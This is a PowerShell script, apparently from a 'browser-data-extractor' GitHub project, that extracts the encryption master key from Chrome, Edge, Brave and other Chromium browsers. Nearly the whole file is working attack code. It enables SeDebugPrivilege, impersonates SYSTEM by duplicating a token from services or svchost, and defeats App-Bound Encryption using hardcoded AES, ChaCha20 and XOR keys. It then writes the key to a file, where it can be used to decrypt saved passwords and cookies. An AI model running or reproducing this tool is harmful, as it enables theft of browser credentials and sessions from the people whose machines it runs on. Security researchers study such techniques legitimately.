# chrome-masterkey-extractor.ps1
# ==============================
# Standalone Chrome Master Key Extractor for Windows.
# Supports v10 (DPAPI) and v20 (App-Bound Encryption) master keys.
#
# Part of: https://github.com/mohanmg04/browser-data-extractor
#
# Usage:
#   .\chrome-masterkey-extractor.ps1
#   .\chrome-masterkey-extractor.ps1 -Browser edge
#   .\chrome-masterkey-extractor.ps1 -Browser brave
#   .\chrome-masterkey-extractor.ps1 -Use32Bit
#   .\chrome-masterkey-extractor.ps1 -NoElevate

param(
    [ValidateSet("chrome","edge","brave","chromium","cft")]
    [string]$Browser = "chrome",
    [switch]$Use32Bit,
    [switch]$NoElevate
)

# -- P/Invoke -----------------------------------------------------------------
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public class K32 {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
}
public class Adv32 {
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool OpenProcessToken(IntPtr proc, uint acc, ref IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool DuplicateTokenEx(IntPtr tok, uint acc, IntPtr attr, int il, int tt, ref IntPtr newTok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool ImpersonateLoggedOnUser(IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool RevertToSelf();
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool AdjustTokenPrivileges(IntPtr tok, bool dis, ref TP tp, uint len, IntPtr prev, IntPtr ret);
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool LookupPrivilegeValue(string sys, string name, ref LUID luid);
    [StructLayout(LayoutKind.Sequential)] public struct LUID { public uint L; public int H; }
    [StructLayout(LayoutKind.Sequential)] public struct LA { public LUID Luid; public uint Attr; }
    [StructLayout(LayoutKind.Sequential)] public struct TP {
        public uint Count;
        [MarshalAs(UnmanagedType.ByValArray, SizeConst=1)] public LA[] Privs;
    }
}
public class Ncp {
    [DllImport("ncrypt.dll", CharSet=CharSet.Unicode)]
    public static extern int NCryptOpenStorageProvider(ref IntPtr ph, string name, int flags);
    [DllImport("ncrypt.dll", CharSet=CharSet.Unicode)]
    public static extern int NCryptOpenKey(IntPtr hp, ref IntPtr hk, string name, int spec, int flags);
    [DllImport("ncrypt.dll")]
    public static extern int NCryptDecrypt(IntPtr hk, byte[] pIn, int cIn, IntPtr pad, byte[] pOut, int cOut, ref int pcb, int flags);
    [DllImport("ncrypt.dll")]
    public static extern int NCryptFreeObject(IntPtr h);
}
public class Bcp {
    [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
    public static extern int BCryptOpenAlgorithmProvider(ref IntPtr ph, string alg, string impl, int flags);
    [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
    public static extern int BCryptSetProperty(IntPtr h, string prop, byte[] val, int len, int flags);
    [DllImport("bcrypt.dll")]
    public static extern int BCryptGenerateSymmetricKey(IntPtr ha, ref IntPtr hk, IntPtr obj, int oLen, byte[] sec, int sLen, int flags);
    [DllImport("bcrypt.dll")]
    public static extern int BCryptDecrypt(IntPtr hk, byte[] pIn, int cIn, IntPtr pad, byte[] pIV, int cIV, byte[] pOut, int cOut, ref int pcb, int flags);
    [DllImport("bcrypt.dll")]
    public static extern int BCryptDestroyKey(IntPtr hk);
    [DllImport("bcrypt.dll")]
    public static extern int BCryptCloseAlgorithmProvider(IntPtr h, int flags);
}
[StructLayout(LayoutKind.Sequential)]
public struct BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO {
    public int cbSize; public int dwInfoVersion;
    public IntPtr pbNonce; public int cbNonce;
    public IntPtr pbAuthData; public int cbAuthData;
    public IntPtr pbTag; public int cbTag;
    public IntPtr pbMacContext; public int cbMacContext;
    public int cbAAD; public long cbData; public int dwFlags;
}
"@ -ErrorAction SilentlyContinue

Add-Type -AssemblyName System.Security

# -- Constants ----------------------------------------------------------------
$NCRYPT_SILENT = 0x40
$SYSTEM_SID    = "S-1-5-18"

# Chrome App-Bound Encryption (v20) constants, selected by key-blob flag:
#   flag 1  : Chrome 127-132  -> built-in AES-256-GCM key
#   flag 2  : Chrome 133-136  -> built-in ChaCha20-Poly1305 key
#   flag 3  : Chrome 137-156  -> CNG "Google Chromekey1" + XOR key
#   flag 4  : Chrome 157+     -> CNG "Google Chromekey2" + XOR key
#   flag 98 : Edge/derived    -> CNG "Google Chromekey1" + XOR key
$FLAG1_AES_KEY = [byte[]]@(
    0xB3,0x1C,0x6E,0x24,0x1A,0xC8,0x46,0x72,
    0x8D,0xA9,0xC1,0xFA,0xC4,0x93,0x66,0x51,
    0xCF,0xFB,0x94,0x4D,0x14,0x3A,0xB8,0x16,
    0x27,0x6B,0xCC,0x6D,0xA0,0x28,0x47,0x87
)
$FLAG2_CHACHA_KEY = [byte[]]@(
    0xE9,0x8F,0x37,0xD7,0xF4,0xE1,0xFA,0x43,
    0x3D,0x19,0x30,0x4D,0xC2,0x25,0x80,0x42,
    0x09,0x0E,0x2D,0x1D,0x7E,0xEA,0x76,0x70,
    0xD4,0x1F,0x73,0x8D,0x08,0x72,0x96,0x60
)
$XOR_KEY_FLAG3 = [byte[]]@(
    0xCC,0xF8,0xA1,0xCE,0xC5,0x66,0x05,0xB8,
    0x51,0x75,0x52,0xBA,0x1A,0x2D,0x06,0x1C,
    0x03,0xA2,0x9E,0x90,0x27,0x4F,0xB2,0xFC,
    0xF5,0x9B,0xA4,0xB7,0x5C,0x39,0x23,0x90
)
$XOR_KEY_FLAG4 = [byte[]]@(
    0x20,0x8A,0x6D,0xA7,0x11,0x4A,0x44,0xE6,
    0xB4,0x63,0x11,0x4B,0xD9,0xDA,0x39,0x7E,
    0x93,0x9A,0xDE,0xFE,0xDB,0xF4,0x58,0x81,
    0x17,0x92,0x6B,0x0F,0x2C,0x50,0x31,0x58
)
$XOR_KEY = $XOR_KEY_FLAG3   # backwards-compatible alias

$LocalStatePaths = @{
    chrome   = "$env:LOCALAPPDATA\Google\Chrome\User Data\Local State"
    edge     = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Local State"
    brave    = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Local State"
    chromium = "$env:LOCALAPPDATA\Chromium\User Data\Local State"
    cft      = "$env:LOCALAPPDATA\Google\Chrome for Testing\User Data\Local State"
}

# -- Helper functions ---------------------------------------------------------

# Returns true if the current process token holds the named privilege.
function Test-PrivInToken {
    param([string]$Name)
    try {
        $privs = (whoami /priv 2>$null | Out-String)
        return $privs -match [regex]::Escape($Name)
    } catch { return $false }
}

function Enable-Priv {
    param([string]$Name)
    $tok = [IntPtr]::Zero
    if (-not [Adv32]::OpenProcessToken([K32]::GetCurrentProcess(), 0x0028, [ref]$tok)) {
        return $false
    }
    $luid = New-Object Adv32+LUID
    if (-not [Adv32]::LookupPrivilegeValue($null, $Name, [ref]$luid)) {
        [void][K32]::CloseHandle($tok)
        return $false
    }
    $tp = New-Object Adv32+TP
    $tp.Count = 1
    $tp.Privs = New-Object Adv32+LA[] 1
    $tp.Privs[0].Luid = $luid
    $tp.Privs[0].Attr = 0x00000002   # SE_PRIVILEGE_ENABLED
    $ok  = [Adv32]::AdjustTokenPrivileges($tok, $false, [ref]$tp, 0, [IntPtr]::Zero, [IntPtr]::Zero)
    $err = [Runtime.InteropServices.Marshal]::GetLastWin32Error()
    [void][K32]::CloseHandle($tok)
    if (-not $ok -or $err -eq 1300) { return $false }
    return $true
}

# Force 32-bit PowerShell (SysWOW64) when requested.
if ($Use32Bit -and [IntPtr]::Size -eq 8) {
    $exe32 = Join-Path $env:WINDIR "SysWOW64\WindowsPowerShell\v1.0\powershell.exe"
    if (Test-Path $exe32) {
        $argList = @("-NoProfile", "-ExecutionPolicy", "Bypass", "-File", $PSCommandPath, "-Use32Bit")
        if ($Browser -ne "chrome") { $argList += @("-Browser", $Browser) }
        Write-Host "[*] Relaunching with 32-bit PowerShell (SysWOW64)..." -ForegroundColor DarkGray
        & $exe32 @argList
        exit $LASTEXITCODE
    } else {
        Write-Host "[!] 32-bit PowerShell not found - continuing as 64-bit." -ForegroundColor Yellow
    }
}

# NOTE: UAC elevation is only requested on the v20 path when an interactive
# desktop is available. Non-interactive sessions (WinRM/SSH) continue without
# elevation instead of silently spawning a hidden elevated process.

function Get-TokenSid {
    param([IntPtr]$TokenHandle)
    try { return (New-Object System.Security.Principal.WindowsIdentity($TokenHandle)).User.Value } catch { return $null }
}

function Invoke-ImpersonateSystem {
    try {
        $id = [System.Security.Principal.WindowsIdentity]::GetCurrent()
        if ($id.User.Value -eq $SYSTEM_SID) { return $true }
    } catch {}

    [void](Enable-Priv "SeDebugPrivilege")
    if (-not (Test-PrivInToken "SeDebugPrivilege")) {
        Write-Host "[-] SeDebugPrivilege not available - run as Administrator (v20 needs SYSTEM impersonation)." -ForegroundColor Red
        return $false
    }

    # Use a non-PPL SYSTEM process. services.exe / svchost.exe run as SYSTEM
    # and are not protected - token duplication works on these.
    $candidatePid = $null
    try {
        $procs = @(Get-Process services -ErrorAction SilentlyContinue) + @(Get-Process svchost -ErrorAction SilentlyContinue)
        foreach ($p in $procs) {
            $ph  = [K32]::OpenProcess(0x1000, $false, $p.Id)
            if ($ph -eq [IntPtr]::Zero) { continue }
            $tok = [IntPtr]::Zero
            if ([Adv32]::OpenProcessToken($ph, 0x0008, [ref]$tok)) {
                if ((Get-TokenSid $tok) -eq $SYSTEM_SID) { $candidatePid = $p.Id }
            }
            if ($tok -ne [IntPtr]::Zero) { [void][K32]::CloseHandle($tok) }
            [void][K32]::CloseHandle($ph)
            if ($candidatePid) { break }
        }
    } catch {}

    if (-not $candidatePid) {
        Write-Host "[-] No accessible SYSTEM process found. Run as Administrator." -ForegroundColor Red
        return $false
    }

    $ph  = [K32]::OpenProcess(0x1000, $false, $candidatePid)
    if ($ph -eq [IntPtr]::Zero) {
        Write-Host "[-] OpenProcess failed: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())" -ForegroundColor Red
        return $false
    }
    $tok = [IntPtr]::Zero
    if (-not [Adv32]::OpenProcessToken($ph, 0xE, [ref]$tok)) {
        Write-Host "[-] OpenProcessToken failed: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())" -ForegroundColor Red
        [void][K32]::CloseHandle($ph)
        return $false
    }
    $dup = [IntPtr]::Zero
    if (-not [Adv32]::DuplicateTokenEx($tok, 0x02000000, [IntPtr]::Zero, 2, 1, [ref]$dup)) {
        Write-Host "[-] DuplicateTokenEx failed: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())" -ForegroundColor Red
        [void][K32]::CloseHandle($tok)
        [void][K32]::CloseHandle($ph)
        return $false
    }

    $ok = [Adv32]::ImpersonateLoggedOnUser($dup)
    [void][K32]::CloseHandle($dup)
    [void][K32]::CloseHandle($tok)
    [void][K32]::CloseHandle($ph)

    if (-not $ok) {
        Write-Host "[-] ImpersonateLoggedOnUser failed: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())" -ForegroundColor Red
        return $false
    }

    try {
        return ([System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value -eq $SYSTEM_SID)
    } catch { return $false }
}

function XorBytes {
    param([byte[]]$A, [byte[]]$B)
    $r = New-Object byte[] $A.Length
    for ($i = 0; $i -lt $A.Length; $i++) { $r[$i] = $A[$i] -bxor $B[$i] }
    return $r
}

function NCryptDecryptData {
    param([byte[]]$Data, [string]$KeyName = "Google Chromekey1")
    $ph = [IntPtr]::Zero; $kh = [IntPtr]::Zero
    $st = [Ncp]::NCryptOpenStorageProvider([ref]$ph, "Microsoft Software Key Storage Provider", 0)
    if ($st -ne 0) { throw "NCryptOpenStorageProvider: 0x$($st.ToString('X8'))" }
    $st = [Ncp]::NCryptOpenKey($ph, [ref]$kh, $KeyName, 0, 0)
    if ($st -ne 0) { throw "NCryptOpenKey($KeyName): 0x$($st.ToString('X8'))" }
    $sz = 0
    [void][Ncp]::NCryptDecrypt($kh, $Data, $Data.Length, [IntPtr]::Zero, $null, 0, [ref]$sz, $NCRYPT_SILENT)
    $out = New-Object byte[] $sz
    $st  = [Ncp]::NCryptDecrypt($kh, $Data, $Data.Length, [IntPtr]::Zero, $out, $sz, [ref]$sz, $NCRYPT_SILENT)
    if ($st -ne 0) { throw "NCryptDecrypt: 0x$($st.ToString('X8'))" }
    [void][Ncp]::NCryptFreeObject($kh)
    [void][Ncp]::NCryptFreeObject($ph)
    return $out[0..($sz-1)]
}

function AesGcmDecrypt {
    param([byte[]]$Key, [byte[]]$IV, [byte[]]$CT, [byte[]]$Tag)
    $ah = [IntPtr]::Zero; $kh = [IntPtr]::Zero
    $st = [Bcp]::BCryptOpenAlgorithmProvider([ref]$ah, "AES", $null, 0)
    if ($st -ne 0) { throw "BCryptOpenAlgorithmProvider: 0x$($st.ToString('X8'))" }
    $cmVal = [Text.Encoding]::Unicode.GetBytes("ChainingModeGCM`0")
    $st = [Bcp]::BCryptSetProperty($ah, "ChainingMode", $cmVal, $cmVal.Length, 0)
    if ($st -ne 0) { throw "BCryptSetProperty: 0x$($st.ToString('X8'))" }
    $st = [Bcp]::BCryptGenerateSymmetricKey($ah, [ref]$kh, [IntPtr]::Zero, 0, $Key, $Key.Length, 0)
    if ($st -ne 0) { throw "BCryptGenerateSymmetricKey: 0x$($st.ToString('X8'))" }
    $nPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal($IV.Length)
    $tPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal($Tag.Length)
    [Runtime.InteropServices.Marshal]::Copy($IV,  0, $nPtr, $IV.Length)
    [Runtime.InteropServices.Marshal]::Copy($Tag, 0, $tPtr, $Tag.Length)
    $ai = New-Object BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO
    $ai.cbSize        = [Runtime.InteropServices.Marshal]::SizeOf($ai)
    $ai.dwInfoVersion = 1
    $ai.pbNonce = $nPtr; $ai.cbNonce = $IV.Length
    $ai.pbTag   = $tPtr; $ai.cbTag   = $Tag.Length
    $aiPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal([Runtime.InteropServices.Marshal]::SizeOf($ai))
    [Runtime.InteropServices.Marshal]::StructureToPtr($ai, $aiPtr, $false)
    $plain = New-Object byte[] $CT.Length; $sz = 0
    $st = [Bcp]::BCryptDecrypt($kh, $CT, $CT.Length, $aiPtr, $null, 0, $plain, $plain.Length, [ref]$sz, 0)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($nPtr)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($tPtr)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($aiPtr)
    [void][Bcp]::BCryptDestroyKey($kh)
    [void][Bcp]::BCryptCloseAlgorithmProvider($ah, 0)
    if ($st -ne 0) { throw "AES-GCM decrypt failed: 0x$($st.ToString('X8'))" }
    return $plain[0..($sz-1)]
}

function ChaCha20Poly1305Decrypt {
    param([byte[]]$Key, [byte[]]$IV, [byte[]]$CT, [byte[]]$Tag)
    $ah = [IntPtr]::Zero; $kh = [IntPtr]::Zero
    $st = [Bcp]::BCryptOpenAlgorithmProvider([ref]$ah, "CHACHA20_POLY1305", $null, 0)
    if ($st -ne 0) { throw "BCryptOpenAlgorithmProvider: 0x$($st.ToString('X8'))" }
    $st = [Bcp]::BCryptGenerateSymmetricKey($ah, [ref]$kh, [IntPtr]::Zero, 0, $Key, $Key.Length, 0)
    if ($st -ne 0) { throw "BCryptGenerateSymmetricKey: 0x$($st.ToString('X8'))" }
    $nPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal($IV.Length)
    $tPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal($Tag.Length)
    [Runtime.InteropServices.Marshal]::Copy($IV,  0, $nPtr, $IV.Length)
    [Runtime.InteropServices.Marshal]::Copy($Tag, 0, $tPtr, $Tag.Length)
    $ai = New-Object BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO
    $ai.cbSize        = [Runtime.InteropServices.Marshal]::SizeOf($ai)
    $ai.dwInfoVersion = 1
    $ai.pbNonce = $nPtr; $ai.cbNonce = $IV.Length
    $ai.pbTag   = $tPtr; $ai.cbTag   = $Tag.Length
    $aiPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal([Runtime.InteropServices.Marshal]::SizeOf($ai))
    [Runtime.InteropServices.Marshal]::StructureToPtr($ai, $aiPtr, $false)
    $plain = New-Object byte[] $CT.Length; $sz = 0
    $st = [Bcp]::BCryptDecrypt($kh, $CT, $CT.Length, $aiPtr, $null, 0, $plain, $plain.Length, [ref]$sz, 0)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($nPtr)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($tPtr)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($aiPtr)
    [void][Bcp]::BCryptDestroyKey($kh)
    [void][Bcp]::BCryptCloseAlgorithmProvider($ah, 0)
    if ($st -ne 0) { throw "ChaCha20-Poly1305 decrypt failed: 0x$($st.ToString('X8'))" }
    return $plain[0..($sz-1)]
}

function ParseKeyBlob {
    param([byte[]]$Data)
    $off = 0
    $hLen = [BitConverter]::ToInt32($Data, $off); $off += 4; $off += $hLen
    $cLen = [BitConverter]::ToInt32($Data, $off); $off += 4
    $flag = $Data[$off]; $off++
    $r = @{ Flag=$flag; Iv=$null; CT=$null; Tag=$null; EncAesKey=$null }
    if ($flag -in @(1,2)) {
        $r.Iv  = $Data[$off..($off+11)]; $off+=12
        $r.CT  = $Data[$off..($off+31)]; $off+=32
        $r.Tag = $Data[$off..($off+15)]
    } elseif ($flag -in @(3,4,98)) {   # 98 = 0x62 (Edge); 4 = Chrome 157+ (Chromekey2)
        $r.EncAesKey = $Data[$off..($off+31)]; $off+=32
        $r.Iv        = $Data[$off..($off+11)]; $off+=12
        $r.CT        = $Data[$off..($off+31)]; $off+=32
        $r.Tag       = $Data[$off..($off+15)]
    } else { throw "Unsupported blob flag: $flag" }
    return $r
}

# -- Main ---------------------------------------------------------------------
Write-Host ""
Write-Host "[*] Chrome Master Key Extractor" -ForegroundColor Cyan
Write-Host "[*] github.com/mohanmg04/browser-data-extractor" -ForegroundColor Cyan
Write-Host ""

$lsPath = $LocalStatePaths[$Browser.ToLower()]
if (-not (Test-Path $lsPath)) {
    Write-Host "[-] Local State not found: $lsPath" -ForegroundColor Red
    exit 1
}

Write-Host "[*] Reading Local State..." -ForegroundColor DarkGray
$ls      = Get-Content $lsPath -Raw | ConvertFrom-Json
$osCrypt = $ls.os_crypt
$isV20   = $null -ne $osCrypt.app_bound_encrypted_key
$isV10   = $null -ne $osCrypt.encrypted_key

Write-Host "[*] Blob type: $(if ($isV20) { 'v20 (App-Bound Encryption)' } else { 'v10 (DPAPI)' })" -ForegroundColor DarkGray

$MasterKey = $null

# -- v20 path -----------------------------------------------------------------
if ($isV20) {
    Write-Host "[*] Decryption path: DPAPI(SYSTEM) -> DPAPI(user) -> NCrypt -> XOR -> AES-GCM" -ForegroundColor DarkGray

    # v20 needs SYSTEM impersonation -> SeDebugPrivilege -> Administrator.
    if (-not (Test-PrivInToken "SeDebugPrivilege")) {
        $sessionId = 0
        try { $sessionId = (Get-Process -Id $PID).SessionId } catch {}
        $interactive = [Environment]::UserInteractive -and ($sessionId -ne 0)

        if (-not $NoElevate -and $interactive) {
            Write-Host "[!] SeDebugPrivilege not present - relaunching via UAC..." -ForegroundColor Yellow
            $argList = "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`""
            if ($Browser -ne "chrome") { $argList += " -Browser $Browser" }
            if ($Use32Bit) { $argList += " -Use32Bit" }
            try {
                $proc = Start-Process -FilePath "powershell.exe" -Verb RunAs -ArgumentList $argList -PassThru
                if ($proc) { $proc.WaitForExit() }
            } catch {
                Write-Host "[-] Auto-elevation failed: $($_.Exception.Message)" -ForegroundColor Red
                Write-Host "[-] Right-click PowerShell and select 'Run as administrator', then run the script again." -ForegroundColor Yellow
                exit 1
            }
            Write-Host "[*] Elevated instance finished. You can close this window." -ForegroundColor DarkGray
            exit 0
        }

        if ($NoElevate) {
            Write-Host "[!] Elevation suppressed (-NoElevate)." -ForegroundColor Yellow
        } else {
            Write-Host "[!] Non-interactive session - UAC prompt cannot be shown." -ForegroundColor Yellow
        }
        Write-Host "[!] Continuing without SeDebugPrivilege; v20 extraction will fail unless running as Administrator/SYSTEM." -ForegroundColor Yellow
    }

    $appEnc  = [Convert]::FromBase64String($osCrypt.app_bound_encrypted_key)
    $hdr     = [Text.Encoding]::ASCII.GetString($appEnc[0..3])
    if ($hdr -ne "APPB") { Write-Host "[-] Invalid APPB header: $hdr" -ForegroundColor Red; exit 1 }
    $encBlob = $appEnc[4..($appEnc.Length-1)]

    # Round 1 - SYSTEM
    Write-Host "[*] Impersonating SYSTEM for DPAPI round 1..." -ForegroundColor DarkGray
    if (-not (Invoke-ImpersonateSystem)) { exit 1 }
    try {
        $first = [System.Security.Cryptography.ProtectedData]::Unprotect(
            $encBlob, $null,
            [System.Security.Cryptography.DataProtectionScope]::CurrentUser
        )
        Write-Host "[*] Round 1 OK ($($first.Length) bytes)" -ForegroundColor DarkGray
    } finally {
        [void][Adv32]::RevertToSelf()
        Write-Host "[*] Reverted to self" -ForegroundColor DarkGray
    }

    # Round 2 - current user
    Write-Host "[*] DPAPI round 2 (current user)..." -ForegroundColor DarkGray
    $second = [System.Security.Cryptography.ProtectedData]::Unprotect(
        $first, $null,
        [System.Security.Cryptography.DataProtectionScope]::CurrentUser
    )
    Write-Host "[*] Round 2 OK ($($second.Length) bytes)" -ForegroundColor DarkGray

    # Parse blob
    Write-Host "[*] Parsing key blob..." -ForegroundColor DarkGray
    $parsed = ParseKeyBlob -Data $second
    $flag   = [int]$parsed.Flag
    Write-Host "[*] Flag: $flag" -ForegroundColor DarkGray

    if ($flag -eq 1) {
        # Chrome 127-132: built-in AES-256-GCM key
        $MasterKey = AesGcmDecrypt -Key $FLAG1_AES_KEY -IV $parsed.Iv -CT $parsed.CT -Tag $parsed.Tag
    }
    elseif ($flag -eq 2) {
        # Chrome 133-136: built-in ChaCha20-Poly1305 key
        $MasterKey = ChaCha20Poly1305Decrypt -Key $FLAG2_CHACHA_KEY -IV $parsed.Iv -CT $parsed.CT -Tag $parsed.Tag
    }
    else {
        # flag 3  (Chrome 137-156) -> Google Chromekey1 + XOR_KEY_FLAG3
        # flag 4  (Chrome 157+)     -> Google Chromekey2 + XOR_KEY_FLAG4
        # flag 98 (Edge/derived)    -> Google Chromekey1 + XOR_KEY_FLAG3
        switch ($flag) {
            3       { $keyName = "Google Chromekey1"; $xorKey = $XOR_KEY_FLAG3 }
            4       { $keyName = "Google Chromekey2"; $xorKey = $XOR_KEY_FLAG4 }
            98      { $keyName = "Google Chromekey1"; $xorKey = $XOR_KEY_FLAG3 }
            default { Write-Host "[-] Unsupported blob flag: $flag" -ForegroundColor Red; exit 1 }
        }
        # NCrypt as SYSTEM
        Write-Host "[*] NCryptDecrypt (SYSTEM, $keyName)..." -ForegroundColor DarkGray
        if (-not (Invoke-ImpersonateSystem)) { exit 1 }
        try {
            $rawAes   = NCryptDecryptData -Data $parsed.EncAesKey -KeyName $keyName
            $finalKey = XorBytes -A $rawAes -B $xorKey
            $MasterKey = AesGcmDecrypt -Key $finalKey -IV $parsed.Iv -CT $parsed.CT -Tag $parsed.Tag
        } finally {
            [void][Adv32]::RevertToSelf()
        }
    }
}

# -- v10 path -----------------------------------------------------------------
elseif ($isV10) {
    Write-Host "[*] Decryption path: DPAPI current user" -ForegroundColor DarkGray
    $enc = [Convert]::FromBase64String($osCrypt.encrypted_key)
    $enc = $enc[5..($enc.Length-1)]
    $MasterKey = [System.Security.Cryptography.ProtectedData]::Unprotect(
        $enc, $null,
        [System.Security.Cryptography.DataProtectionScope]::CurrentUser
    )
}
else {
    Write-Host "[-] No encrypted key found in Local State." -ForegroundColor Red
    exit 1
}

# -- Output -------------------------------------------------------------------
if (-not $MasterKey -or $MasterKey.Length -eq 0) {
    Write-Host "[-] Master key extraction failed." -ForegroundColor Red
    exit 1
}

$Hex = [BitConverter]::ToString($MasterKey).Replace("-","").ToLower()

Write-Host ""
Write-Host ("=" * 64) -ForegroundColor Green
Write-Host "[+] MASTER KEY EXTRACTED" -ForegroundColor Green
Write-Host ("=" * 64) -ForegroundColor Green
Write-Host "Length : $($MasterKey.Length) bytes" -ForegroundColor White
Write-Host "Hex    : " -ForegroundColor White -NoNewline
Write-Host $Hex -ForegroundColor Yellow
Write-Host ("=" * 64) -ForegroundColor Green
Write-Host ""

"MASTER_KEY=$Hex" | Out-File ".\master_key.txt" -Encoding ASCII
Write-Host "[+] Saved to: master_key.txt" -ForegroundColor Green
